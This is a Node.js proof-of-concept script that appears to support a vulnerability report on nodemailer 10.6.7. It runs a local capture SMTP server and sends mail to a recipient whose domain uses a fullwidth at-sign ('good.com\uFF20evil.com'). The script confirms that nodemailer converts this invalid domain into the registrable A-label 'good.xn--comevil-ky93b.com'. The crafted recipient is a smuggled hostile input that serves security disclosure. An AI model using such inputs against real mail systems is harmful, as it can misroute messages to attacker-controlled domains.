import net from "node:net";
import { existsSync, readFileSync } from "node:fs";
import { createRequire } from "node:module";
import { join } from "node:path";
import { domainToASCII } from "node:url";

const nodeModulesDir = process.env.NODEMAILER_NODE_MODULES;
if (!nodeModulesDir || !existsSync(join(nodeModulesDir, "nodemailer/package.json"))) {
  console.error("Set NODEMAILER_NODE_MODULES to a node_modules containing nodemailer@10.6.7");
  process.exit(1);
}
const installedVersion = JSON.parse(
  readFileSync(join(nodeModulesDir, "nodemailer/package.json"), "utf8"),
).version;
if (installedVersion !== "10.6.7") {
  console.error(`Expected nodemailer@10.6.7, found ${installedVersion}`);
  process.exit(1);
}
const require = createRequire(join(nodeModulesDir, "nodemailer/package.json"));
const nodemailer = require("nodemailer");

const host = "172.31.2.11";
const port = 39633;
const rawDomain = "good.com\uFF20evil.com";
const recipient = `user@${rawDomain}`;

const captured = { mailFrom: null, rcpt: [], data: "" };
const server = net.createServer((socket) => {
  let buffer = "";
  let inData = false;
  socket.write("220 capture.local ESMTP\r\n");
  socket.on("data", (chunk) => {
    buffer += chunk.toString("utf8");
    if (inData) {
      const end = buffer.indexOf("\r\n.\r\n");
      if (end === -1) return;
      captured.data += buffer.slice(0, end);
      buffer = buffer.slice(end + 5);
      inData = false;
      socket.write("250 2.0.0 queued\r\n");
    }
    for (;;) {
      const index = buffer.indexOf("\r\n");
      if (index === -1) break;
      const line = buffer.slice(0, index);
      buffer = buffer.slice(index + 2);
      if (/^(EHLO|HELO)\b/i.test(line)) socket.write("250-localhost\r\n250 OK\r\n");
      else if (/^MAIL FROM:/i.test(line)) {
        captured.mailFrom = line;
        socket.write("250 OK\r\n");
      } else if (/^RCPT TO:/i.test(line)) {
        captured.rcpt.push(line);
        socket.write("250 OK\r\n");
      } else if (/^DATA\b/i.test(line)) {
        inData = true;
        socket.write("354 End data with <CR><LF>.<CR><LF>\r\n");
        break;
      } else if (/^QUIT\b/i.test(line)) {
        socket.write("221 Bye\r\n");
        socket.end();
      } else {
        socket.write("250 OK\r\n");
      }
    }
  });
});
await new Promise((resolveListen, rejectListen) => {
  server.once("error", rejectListen);
  server.listen(port, host, resolveListen);
});

console.log(`nodemailer version: ${installedVersion}`);
console.log(`raw recipient: ${JSON.stringify(recipient)}`);
console.log(`node_domainToASCII(raw domain): ${JSON.stringify(domainToASCII(rawDomain))}`);
const transport = nodemailer.createTransport({
  host,
  port,
  secure: false,
  ignoreTLS: true,
  tls: { rejectUnauthorized: false },
});
try {
  const info = await transport.sendMail({
    from: "security@example.com",
    to: recipient,
    subject: "Proof",
    text: "capture",
  });
  console.log(`listener: ${host}:${port}`);
  console.log(`envelope_to: ${JSON.stringify(info.envelope.to)}`);
  console.log(`smtp_mail_from: ${captured.mailFrom}`);
  console.log(`smtp_rcpt_to: ${JSON.stringify(captured.rcpt)}`);
  if (info.envelope.to[0] !== "user@good.xn--comevil-ky93b.com") {
    throw new Error("expected manufactured A-label domain");
  }
} finally {
  transport.close();
  await new Promise((resolveClose) => server.close(resolveClose));
}

console.log("RESULT: UTS-46 rejection turned into registrable A-label good.xn--comevil-ky93b.com");
